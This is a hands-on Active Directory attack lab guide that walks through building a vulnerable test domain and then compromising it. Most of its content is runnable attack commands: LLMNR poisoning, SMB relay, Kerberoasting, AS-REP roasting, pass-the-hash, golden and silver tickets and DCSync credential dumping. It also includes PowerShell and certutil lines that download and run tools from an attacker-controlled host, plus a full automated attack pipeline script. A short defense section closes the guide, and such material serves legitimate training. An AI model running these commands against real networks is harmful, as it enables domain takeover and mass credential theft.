# Windows & Active Directory Hacking — Lab

## Overview

Active Directory is the backbone of enterprise Windows networks. Attacking it is how real breaches spread from one workstation to the entire domain. All labs on your **own domain lab**.

---

## 1. Set Up a Domain Lab

### Requirements
- Windows Server 2019/2022 VM (Domain Controller) — 4GB RAM minimum
- Windows 10/11 VM (Domain-joined workstation) — 2GB RAM minimum
- Your Linux attack machine

### Quick Lab with Automated Scripts

```powershell
# On Domain Controller (run as Administrator in PowerShell)
# Install AD DS role
Install-WindowsFeature -Name AD-Domain-Services -IncludeManagementTools

# Create the forest
Install-ADDSForest `
    -DomainName "lab.local" `
    -DomainNetbiosName "LAB" `
    -ForestMode "WinThreshold" `
    -DomainMode "WinThreshold" `
    -SafeModeAdministratorPassword (ConvertTo-SecureString "Passw0rd!" -AsPlainText -Force) `
    -InstallDNS `
    -Force

# After reboot, create vulnerable users
New-ADUser -Name "John Smith" -SamAccountName "john" -AccountPassword (ConvertTo-SecureString "Password1" -AsPlainText -Force) -Enabled $true -PasswordNeverExpires $true

New-ADUser -Name "SQL Service" -SamAccountName "svc_sql" -AccountPassword (ConvertTo-SecureString "SQLservice2024!" -AsPlainText -Force) -Enabled $true -PasswordNeverExpires $true
# Add SPN for kerberoasting
setspn -A MSSQLSvc/sqlserver.lab.local:1433 lab\svc_sql

New-ADUser -Name "Backup Service" -SamAccountName "svc_backup" -AccountPassword (ConvertTo-SecureString "Backup123!" -AsPlainText -Force) -Enabled $true -PasswordNeverExpires $true
setspn -A BACKUP/fileserver.lab.local lab\svc_backup

New-ADUser -Name "Jane Admin" -SamAccountName "jane_admin" -AccountPassword (ConvertTo-SecureString "Admin2024!" -AsPlainText -Force) -Enabled $true -PasswordNeverExpires $true
Add-ADGroupMember "Domain Admins" -Members "jane_admin"
Add-ADGroupMember "Enterprise Admins" -Members "jane_admin"

# Create user WITHOUT Kerberos pre-authentication (vulnerable to AS-REP roasting)
New-ADUser -Name "Legacy App" -SamAccountName "svc_legacy" -AccountPassword (ConvertTo-SecureString "LegacyApp1!" -AsPlainText -Force) -Enabled $true -PasswordNeverExpires $true
Set-ADAccountControl -Identity svc_legacy -DoesNotRequirePreAuth $true

# Disable Windows Defender (lab only!)
Set-MpPreference -DisableRealtimeMonitoring $true

# Join workstation VM
# On Windows 10/11 VM:
Add-Computer -DomainName "lab.local" -Credential lab\administrator -Restart
```

---

## 2. Initial Enumeration — From Linux Attack Machine

### Install Impacket suite

```bash
# Install system dependencies
sudo apt install -y python3-pip python3-venv git

# Clone and install Impacket
git clone https://github.com/fortra/impacket.git /opt/impacket
cd /opt/impacket
python3 -m pip install .

# Verify installation
GetADUsers.py -h
```

### Enumerate domain via SMB/LDAP

```bash
# enum4linux-ng — comprehensive SMB/LDAP enumeration
git clone https://github.com/cddmp/enum4linux-ng.git /opt/enum4linux-ng
cd /opt/enum4linux-ng
python3 -m pip install -r requirements.txt

# Run full enumeration
./enum4linux-ng.py -A -u 'john' -p 'Password1' DC_IP

# Specific enumeration
./enum4linux-ng.py -u 'john' -p 'Password1' -U DC_IP  # Users only
./enum4linux-ng.py -u 'john' -p 'Password1' -G DC_IP  # Groups only
./enum4linux-ng.py -u 'john' -p 'Password1' -S DC_IP  # Shares only
./enum4linux-ng.py -u 'john' -p 'Password1' -P DC_IP  # Password policy
```

### Impacket enumeration commands

```bash
# List all domain users
GetADUsers.py -all lab.local/john:Password1 -dc-ip DC_IP

# List domain groups
GetADUsers.py lab.local/john:Password1 -dc-ip DC_IP

# Dump SMB shares (null session if allowed)
smbclient -L //DC_IP -N

# Enum4Linux via SMB
smbmap -H DC_IP -u john -p Password1

# Check SMB signing status (required for relay to work)
crackmapexec smb TARGET_IP --gen-relay-list relay_targets.txt
```

### From Windows (post-exploitation)

```powershell
# Basic domain info
whoami
whoami /groups
whoami /priv
net user /domain
net group "Domain Admins" /domain
net group "Domain Computers" /domain
net group "Enterprise Admins" /domain
net accounts /domain

# PowerShell AD module
Get-ADUser -Filter * -Properties * | Select samaccountname,title,description,lastlogondate
Get-ADGroup -Filter * | Select Name, SamAccountName
Get-ADComputer -Filter * | Select Name, OperatingSystem, LastLogonDate
Get-ADUser -Filter {ServicePrincipalName -ne "$null"} -Properties ServicePrincipalName  # Kerberoastable

# PowerView (download and import)
IEX (New-Object Net.WebClient).DownloadString('http://YOUR_IP/PowerView.ps1')
Get-NetUser | Select samaccountname,description,lastlogon
Get-NetGroup -GroupName "Domain Admins" | Select member
Get-NetComputer | Select dnshostname,operatingsystem
Find-LocalAdminAccess
Get-NetSession -ComputerName DC01
Get-DomainPolicy
```

---

## 3. LLMNR/NBT-NS Poisoning with Responder

When Windows machines fail DNS resolution, they broadcast LLMNR and NBT-NS queries. Responder answers these spoofed queries and captures NetNTLMv2 hashes.

```bash
# Install Responder
git clone https://github.com/lgandx/Responder.git /opt/Responder
cd /opt/Responder

# Run Responder (requires root for port 445/SMB)
sudo python3 Responder.py -I eth0 -rdwv

# Flags:
# -I eth0    — network interface
# -r         — enable rogue authentication
# -d         — enable DHCP answer
# -w         — start WPAD rogue proxy server
# -v         — verbose

# Output captures go to:
ls -la /opt/Responder/logs/
# Files: SMB-NTLMv2-SSP-10.0.0.5.txt
#        HTTP-NTLMv2-10.0.0.5.txt

# Crack the captured NetNTLMv2 hash (mode 5600)
hashcat -m 5600 /opt/Responder/logs/SMB-NTLMv2-SSP-10.0.0.5.txt /usr/share/wordlists/rockyou.txt --force

# Show cracked passwords
hashcat -m 5600 --show /opt/Responder/logs/SMB-NTLMv2-SSP-10.0.0.5.txt
```

### Trigger a hash capture manually

```bash
# From Windows VM, try to access a nonexistent share:
net use \\nonexistent\share
# Or just type: \\doesnotexist\share in Explorer

# You can also force LLMNR with:
ping -n 1 nonexistenthost
```

---

## 4. SMB Relay Attack

Instead of cracking, relay the captured NetNTLMv2 hash to another machine where the victim has admin access.

```bash
# Step 1: Find targets WITHOUT SMB signing (required for relay)
crackmapexec smb 192.168.1.0/24 --gen-relay-list targets.txt

# Step 2: Edit Responder.conf to disable SMB and HTTP
vim /opt/Responder/Responder.conf
# Set: SMB = Off
# Set: HTTP = Off
# (This prevents Responder from consuming the hashes — ntlmrelayx will handle them)

# Step 3: Start Responder (only poisoning, not capturing SMB/HTTP)
sudo python3 Responder.py -I eth0 -rdwv

# Step 4: Start ntlmrelayx to relay captured hashes
sudo python3 ntlmrelayx.py -tf targets.txt -smb2support

# Step 5: Optionally launch an interactive shell on successful relay
sudo python3 ntlmrelayx.py -tf targets.txt -smb2support -i
# When relay succeeds, connect: nc 127.0.0.1 11000

# Step 6: Dump SAM hashes from relayed target
sudo python3 ntlmrelayx.py -tf targets.txt -smb2support -socks
# Then use proxychains to tunnel through compromised machine

# Execute command on relay target
sudo python3 ntlmrelayx.py -tf targets.txt -smb2support -c "whoami /all"
```

---

## 5. Kerberoasting

Service account passwords can be cracked offline from Kerberos TGS tickets.

### From Linux with Impacket

```bash
# Request TGS tickets for all accounts with SPNs
GetUserSPNs.py lab.local/john:Password1 -dc-ip DC_IP

# Request + export hashes for cracking
GetUserSPNs.py lab.local/john:Password1 -dc-ip DC_IP -request -outputfile kerb_hashes.txt

# Crack with hashcat (mode 13100 = Kerberos 5 TGS-REP etype 23)
hashcat -m 13100 kerb_hashes.txt /usr/share/wordlists/rockyou.txt --force

# Crack with John the Ripper
john --format=krb5tgs --wordlist=/usr/share/wordlists/rockyou.txt kerb_hashes.txt
```

### From Windows with Rubeus

```cmd
# Download Rubeus to target (after initial foothold)
# From attack machine: python3 -m http.server 80
# From Windows: certutil -urlcache -f http://YOUR_IP/Rubeus.exe Rubeus.exe

# Kerberoast all accounts
Rubeus.exe kerberoast /outfile:hashes.txt /format:hashcat

# Kerberoast with specific encryption type
Rubeus.exe kerberoast /tgtdeleg /outfile:hashes.txt

# Crack
hashcat -m 13100 hashes.txt rockyou.txt
```

### From Windows with PowerShell

```powershell
# Request TGS ticket for specific SPN
Add-Type -AssemblyName System.IdentityModel
New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken -ArgumentList "MSSQLSvc/sqlserver.lab.local"

# Extract with Mimikatz
klist
mimikatz # kerberos::list /export
```

---

## 6. AS-REP Roasting

Attacks users who don't require Kerberos pre-authentication — their AS-REP data can be cracked offline.

### From Linux

```bash
# Find AS-REP roastable users (requires valid domain creds)
GetNPUsers.py lab.local/john:Password1 -dc-ip DC_IP

# Request AS-REP hashes
GetNPUsers.py lab.local/john:Password1 -dc-ip DC_IP -request -outputfile asrep_hashes.txt

# From a user list (if you have one)
GetNPUsers.py lab.local/ -dc-ip DC_IP -usersfile users.txt -format hashcat -outputfile asrep_hashes.txt

# Crack with hashcat (mode 18200 = AS-REP)
hashcat -m 18200 asrep_hashes.txt /usr/share/wordlists/rockyou.txt --force
```

### From Windows

```cmd
Rubeus.exe asreproast /outfile:asrep_hashes.txt /format:hashcat
```

---

## 7. Pass-the-Hash (PtH)

With just the NTLM hash (not the plaintext password), authenticate to other machines. Works because NTLM auth uses hash, not password.

### Obtain hashes first

```bash
# Dump hashes from compromised machine
impacket-secretsdump lab.local/administrator:Password1@TARGET_IP

# From Windows (Mimikatz)
# mimikatz # privilege::debug
# mimikatz # sekurlsa::logonpasswords
```

### PtH via Impacket (from Linux)

```bash
# Format: LMHASH:NTHASH — LM can be all zeros if unknown
# Blank LM hash = aad3b435b51404eeaad3b435b51404ee

# Pass-the-hash with psexec (writes a service — noisy)
impacket-psexec -hashes aad3b435b51404eeaad3b435b51404ee:NTHASH lab.local/Administrator@TARGET_IP

# Pass-the-hash with wmiexec (uses WMI — less noisy)
impacket-wmiexec -hashes aad3b435b51404eeaad3b435b51404ee:NTHASH lab.local/Administrator@TARGET_IP

# Pass-the-hash with smbexec (uses SMB named pipes)
impacket-smbexec -hashes aad3b435b51404eeaad3b435b51404ee:NTHASH lab.local/Administrator@TARGET_IP

# Pass-the-hash with atexec (scheduled task)
impacket-atexec -hashes aad3b435b51404eeaad3b435b51404ee:NTHASH lab.local/Administrator@TARGET_IP "whoami"

# Pass-the-hash with dcomexec (DCOM — multiple methods)
impacket-dcomexec -hashes aad3b435b51404eeaad3b435b51404ee:NTHASH lab.local/Administrator@TARGET_IP
```

### CrackMapExec — Swiss army knife for PtH

```bash
# Spray hash across subnet to find where it works
crackmapexec smb 192.168.1.0/24 -u Administrator -H NTHASH --local-auth

# Execute command on all machines where hash works
crackmapexec smb 192.168.1.0/24 -u Administrator -H NTHASH -x "whoami"

# Dump SAM on all accessible machines
crackmapexec smb 192.168.1.0/24 -u Administrator -H NTHASH --sam

# Dump LSA secrets
crackmapexec smb 192.168.1.0/24 -u Administrator -H NTHASH --lsa

# Check RDP access
crackmapexec rdp 192.168.1.0/24 -u Administrator -H NTHASH

# WinRM access
crackmapexec winrm 192.168.1.0/24 -u Administrator -H NTHASH
```

### PtH via Mimikatz (from Windows)

```cmd
mimikatz.exe
privilege::debug
sekurlsa::logonpasswords

# Launch a new process with the stolen token
sekurlsa::pth /user:Administrator /domain:lab.local /ntlm:NTHASH /run:cmd.exe

# In the new cmd window, you're Administrator
whoami
dir \\DC01\c$
```

---

## 8. Golden Ticket Attack

If you compromise the Domain Controller and dump the KRBTGT account hash, you can forge Kerberos TGTs granting access to ANY service/computer in the domain.

### Dump KRBTGT hash

```bash
# Dump all domain hashes from DC (requires Domain Admin)
impacket-secretsdump lab.local/Administrator:Password1@DC_IP

# Dump just the KRBTGT account
impacket-secretsdump -just-dc-user krbtgt lab.local/Administrator:Password1@DC_IP

# Output includes:
# krbtgt:502:aad3b435b51404eeaad3b435b51404ee:KRBTGT_NTHASH:::
```

### Forge and use Golden Ticket

```bash
# Get domain SID first
impacket-lookupsid lab.local/Administrator:Password1@DC_IP
# Look for: Domain SID is: S-1-5-21-XXXXXXXXXX-XXXXXXXXXX-XXXXXXXXXX

# Forge Golden Ticket
impacket-ticketer -nthash KRBTGT_NTHASH -domain-sid S-1-5-21-XXXXXXXXXX-XXXXXXXXXX-XXXXXXXXXX -domain lab.local Administrator

# Export the ticket
export KRB5CCNAME=Administrator.ccache

# Now access any resource in the domain with Kerberos auth
impacket-psexec -k -no-pass lab.local/Administrator@TARGET_IP
impacket-wmiexec -k -no-pass lab.local/Administrator@TARGET_IP
impacket-secretsdump -k -no-pass lab.local/Administrator@DC_IP
```

### Via Mimikatz (from Windows)

```cmd
mimikatz.exe
privilege::debug

# Dump KRBTGT hash
lsadump::dcsync /domain:lab.local /user:krbtgt

# Forge golden ticket
kerberos::golden /user:Administrator /domain:lab.local /sid:S-1-5-21-XXX-XXX-XXX /krbtgt:KRBTGT_NTHASH /id:500 /ptt

# Open a new command prompt with the ticket
misc::cmd

# Access any resource
dir \\DC01\c$
psexec \\DC01 cmd
```

---

## 9. DCSync Attack

Replicate domain credentials from the DC without running code on it. Requires accounts with Replicating Directory Changes rights (Domain Admins, Enterprise Admins, or explicitly delegated).

### Via Impacket

```bash
# Dump all domain hashes via DCSync
impacket-secretsdump -just-dc lab.local/Administrator:Password1@DC_IP

# Dump specific user
impacket-secretsdump -just-dc-user krbtgt lab.local/Administrator:Password1@DC_IP
impacket-secretsdump -just-dc-user Administrator lab.local/Administrator:Password1@DC_IP

# Output format for each user:
# username:RID:LM_hash:NTLM_hash:::

# Dump NTDS.dit (full AD database)
impacket-secretsdump -ntds /path/to/ntds.dit -system /path/to/SYSTEM LOCAL
```

### Via Mimikatz

```cmd
mimikatz.exe
privilege::debug

# DCSync specific user
lsadump::dcsync /domain:lab.local /user:Administrator

# DCSync all users
lsadump::dcsync /domain:lab.local /all

# Output includes NTLM hash for each user
```

---

## 10. BloodHound — Map Attack Paths in the Domain

BloodHound visualizes Active Directory as a graph and finds the shortest path to Domain Admin.

### Install and setup

```bash
# Install Neo4j (graph database backend)
sudo apt install -y neo4j openjdk-11-jdk
sudo systemctl start neo4j
# Default credentials: neo4j / neo4j
# Access: http://localhost:7474

# Download BloodHound
wget https://github.com/BloodHoundAD/BloodHound/releases/latest/download/BloodHound-linux-x64.zip
unzip BloodHound-linux-x64.zip

# Change default password on first run
# http://localhost:7474 → change to: BloodHound / YourPassword

# Launch BloodHound
./BloodHound --no-sandbox
```

### Collect data with SharpHound (from Windows VM)

```cmd
# Download SharpHound from BloodHound releases
certutil -urlcache -f http://YOUR_IP/SharpHound.exe SharpHound.exe

# Collect all data
SharpHound.exe -c All

# Collect specific collection methods
SharpHound.exe -c Session,Group,ACL

# Output: YYYYMMDD_HHMMSS_BloodHound.zip
```

### Collect data with bloodhound-python (from Linux)

```bash
# Install
pip3 install bloodhound

# Collect all data
bloodhound-python -d lab.local -u john -p Password1 -ns DC_IP -dc DC_IP -c All

# Collect specific data
bloodhound-python -d lab.local -u john -p Password1 -dc DC_IP -c DCTune,Session,LoggedOn,Group

# Import the resulting JSON files into BloodHound
# Drag and drop into BloodHound GUI, or upload via UI
```

### Key BloodHound queries

```
- Find all Domain Admins
- Shortest Paths to Domain Admins
- Find Principals with DCSync Rights
- Find Kerberoastable Users
- Find AS-REP Roastable Users
- Find Computers where Domain Users are Local Admin
- Find all paths to Domain Admins from owned users
- Shortest Paths from Owned Principals
- Find Workstations where Domain Admins are Logged In
```

### Mark owned users in BloodHound

```
Right-click user → Mark User as Owned
Then use: Shortest Paths to Domain Admins from Owned Principals
```

---

## 11. Password Spraying

Spray one password across many accounts to avoid lockouts.

### Via CrackMapExec

```bash
# Spray a single password
crackmapexec smb 192.168.1.0/24 -u users.txt -p 'Spring2024!' --continue-on-success

# Spray from domain user list
crackmapexec smb DC_IP -u users.txt -p 'Password123' -d lab.local --continue-on-success

# Spray NTLM hash
crackmapexec smb 192.168.1.0/24 -u users.txt -H NTHASH --continue-on-success

# Check password policy first
crackmapexec smb DC_IP -u john -p Password1 --pass-pol
# Shows: lockout threshold, lockout observation window
```

### Via Kerbrute

```bash
# Install
wget https://github.com/ropnop/kerbrute/releases/latest/download/kerbrute_linux_amd64
chmod +x kerbrute_linux_amd64

# Password spray (one password, many users)
./kerbrute_linux_amd64 passwordspray -d lab.local --dc DC_IP users.txt 'Password123'

# Brute force (many passwords, one user) — risky
./kerbrute_linux_amd64 bruteuser -d lab.local --dc DC_IP passwords.txt Administrator

# User enumeration (find valid users without auth)
./kerbrute_linux_amd64 userenum -d lab.local --dc DC_IP users.txt
```

---

## 12. Silver Ticket Attack

Silver Tickets forge Kerberos service tickets (TGS). Unlike Golden Tickets (which need KRBTGT), Silver Tickets only need the target service account's NTLM hash and grant access only to that specific service.

```bash
# Dump service account hash first (e.g., from Kerberoasting)
# Then forge a Silver Ticket for that service

impacket-ticketer -nthash SERVICE_NTHASH -domain-sid DOMAIN_SID -domain lab.local -spn MSSQLSvc/sqlserver.lab.local Administrator

export KRB5CCNAME=Administrator.ccache

# Access the specific service
impacket-mssqlclient -k -no-pass lab.local/Administrator@sqlserver.lab.local
```

---

## 13. Pass-the-Ticket (PtT)

Use captured Kerberos tickets instead of NTLM hashes.

### From Linux

```bash
# Export tickets from a compromised session (Linux)
# Tickets are in /tmp/krb5cc_* or specified by KRB5CCNAME

# Use export tickets
export KRB5CCNAME=/path/to/ticket.ccache
impacket-psexec -k -no-pass lab.local/Administrator@TARGET_IP
```

### From Windows (Mimikatz)

```cmd
mimikatz.exe
privilege::debug

# Export all tickets
sekurlsa::tickets /export

# Import a ticket
kerberos::ptt ticket.kirbi

# List current tickets
klist
```

---

## 14. Full AD Attack Pipeline Script

```bash
#!/bin/bash
# ad-attack-pipeline.sh — automated AD enumeration and attack

DC="$1"
USER="$2"
PASS="$3"
DOMAIN="lab.local"

usage() {
    echo "Usage: $0 <DC_IP> <username> <password>"
    echo "Example: $0 10.0.0.5 john Password1"
    exit 1
}

[ -z "$DC" ] && usage
[ -z "$USER" ] && usage
[ -z "$PASS" ] && usage

OUTDIR="ad_recon_$(date +%Y%m%d_%H%M%S)"
mkdir -p "$OUTDIR"

echo "========================================="
echo " Active Directory Attack Pipeline"
echo " DC: $DC | User: $USER | Domain: $DOMAIN"
echo " Output: $OUTDIR/"
echo "========================================="

# 1. Basic domain enumeration
echo -e "\n[1] Enumerating domain users..."
GetADUsers.py -all "$DOMAIN/$USER:$PASS@$DC" -dc-ip "$DC" 2>/dev/null | tee "$OUTDIR/users.txt"

echo -e "\n[2] Password policy..."
crackmapexec smb "$DC" -u "$USER" -p "$PASS" --pass-pol 2>/dev/null | tee "$OUTDIR/passpol.txt"

# 2. Extract username list
grep -oP '^[a-zA-Z0-9._-]+' "$OUTDIR/users.txt" | sort -u > "$OUTDIR/userlist.txt"
echo -e "\n[3] Found $(wc -l < "$OUTDIR/userlist.txt") users"

# 3. Kerberoasting
echo -e "\n[4] Kerberoasting..."
GetUserSPNs.py "$DOMAIN/$USER:$PASS@$DC" -dc-ip "$DC" -request -outputfile "$OUTDIR/kerb_hashes.txt" 2>/dev/null
if [ -f "$OUTDIR/kerb_hashes.txt" ] && [ -s "$OUTDIR/kerb_hashes.txt" ]; then
    echo "  [+] Kerberoast tickets saved to $OUTDIR/kerb_hashes.txt"
    echo "  [+] Crack: hashcat -m 13100 $OUTDIR/kerb_hashes.txt /usr/share/wordlists/rockyou.txt"
else
    echo "  [-] No kerberoastable accounts found"
fi

# 4. AS-REP roasting
echo -e "\n[5] AS-REP roasting..."
GetNPUsers.py "$DOMAIN/$USER:$PASS@$DC" -dc-ip "$DC" -request -outputfile "$OUTDIR/asrep_hashes.txt" 2>/dev/null
if [ -f "$OUTDIR/asrep_hashes.txt" ] && [ -s "$OUTDIR/asrep_hashes.txt" ]; then
    echo "  [+] AS-REP hashes saved to $OUTDIR/asrep_hashes.txt"
    echo "  [+] Crack: hashcat -m 18200 $OUTDIR/asrep_hashes.txt /usr/share/wordlists/rockyou.txt"
else
    echo "  [-] No AS-REP roastable accounts found"
fi

# 5. BloodHound collection
echo -e "\n[6] BloodHound data collection..."
bloodhound-python -d "$DOMAIN" -u "$USER" -p "$PASS" -dc "$DC" -ns "$DC" -c All --zip -o "$OUTDIR/bloodhound" 2>/dev/null
if [ -f "$OUTDIR/bloodhound/"*.zip ]; then
    echo "  [+] BloodHound data saved to $OUTDIR/bloodhound/"
    echo "  [+] Import ZIP into BloodHound GUI"
else
    echo "  [-] BloodHound collection failed (try SharpHound from Windows)"
fi

# 6. SMB share enumeration
echo -e "\n[7] SMB shares on DC..."
smbmap -H "$DC" -u "$USER" -p "$PASS" -d "$DOMAIN" 2>/dev/null | tee "$OUTDIR/smb_shares.txt"

# 7. Check for SMB signing (relay attack potential)
echo -e "\n[8] Checking SMB signing on DC..."
crackmapexec smb "$DC" --gen-relay-list "$OUTDIR/relay_targets.txt" 2>/dev/null
if [ -s "$OUTDIR/relay_targets.txt" ]; then
    echo "  [!] SMB signing NOT required on DC — relay attack possible!"
else
    echo "  [+] SMB signing enforced"
fi

# 8. Domain trusts
echo -e "\n[9] Domain trusts..."
impacket-getTGT "$DOMAIN/$USER:$PASS" -dc-ip "$DC" 2>/dev/null
export KRB5CCNAME="${USER}.ccache"

echo -e "\n========================================="
echo " Pipeline complete. Results in: $OUTDIR/"
echo "========================================="
echo ""
echo "Next steps:"
echo "  1. Crack hashes: hashcat -m 13100 $OUTDIR/kerb_hashes.txt rockyou.txt"
echo "  2. Import BloodHound: drag $OUTDIR/bloodhound/*.zip into BloodHound"
echo "  3. Check for DCSync: impacket-secretsdump -just-dc $DOMAIN/Administrator@DC_IP"
echo "  4. Spray passwords: crackmapexec smb SUBNET -u $OUTDIR/userlist.txt -p 'password'"
```

---

## Tools Summary

| Tool | Purpose | Source |
|---|---|---|
| **Impacket** | AD protocol suite (secretsdump, psexec, wmiexec, GetUserSPNs) | `github.com/fortra/impacket` |
| **Responder** | LLMNR/NBT-NS/mDNS poisoning for hash capture | `github.com/lgandx/Responder` |
| **BloodHound** | Attack path visualization and analysis | `github.com/BloodHoundAD/BloodHound` |
| **Mimikatz** | Credential dumping, DCSync, Golden/Silver Tickets | `github.com/gentilkiwi/mimikatz` |
| **Rubeus** | Kerberos toolkit (roasting, ticket management) | `github.com/GhostPack/Rubeus` |
| **CrackMapExec** | Post-exploitation Swiss Army knife | `github.com/byt3bl33d3r/CrackMapExec` |
| **enum4linux-ng** | SMB/LDAP enumeration | `github.com/cddmp/enum4linux-ng` |
| **Kerbrute** | Kerberos brute force and user enumeration | `github.com/ropnop/kerbrute` |

---

## Defense Notes

- **Enable SMB signing** — prevents SMB relay attacks entirely; Group Policy: `Microsoft network server: Digitally sign communications (always)` = Enabled
- **Disable LLMNR and NBT-NS** via Group Policy: `Computer Configuration → Administrative Templates → Network → DNS Client → Turn off multicast name resolution` = Enabled
- **Use Managed Service Accounts (gMSA)** — automatic, complex password rotation for service accounts eliminates Kerberoasting value
- **Deploy LAPS (Local Administrator Password Solution)** — unique local admin passwords per machine prevents lateral movement
- **Enable AES Kerberos encryption** — disable RC4 encryption to make ticket cracking harder
- **Monitor Event IDs**: 4769 (Kerberos service ticket — kerberoasting), 4662 (DCSync detection), 4672 (special privileges assigned), 4624 with LogonType 3 and non-domain computer (PtH)
- **Tiered admin model**: Tier 0 (Domain Admins), Tier 1 (Server Admins), Tier 2 (Workstation Admins) — no crossover
- **Audit Kerberos delegation**: Remove unconstrained delegation; replace with constrained or resource-based delegation
- After the lab: run BloodHound against your own domain and find your attack surface
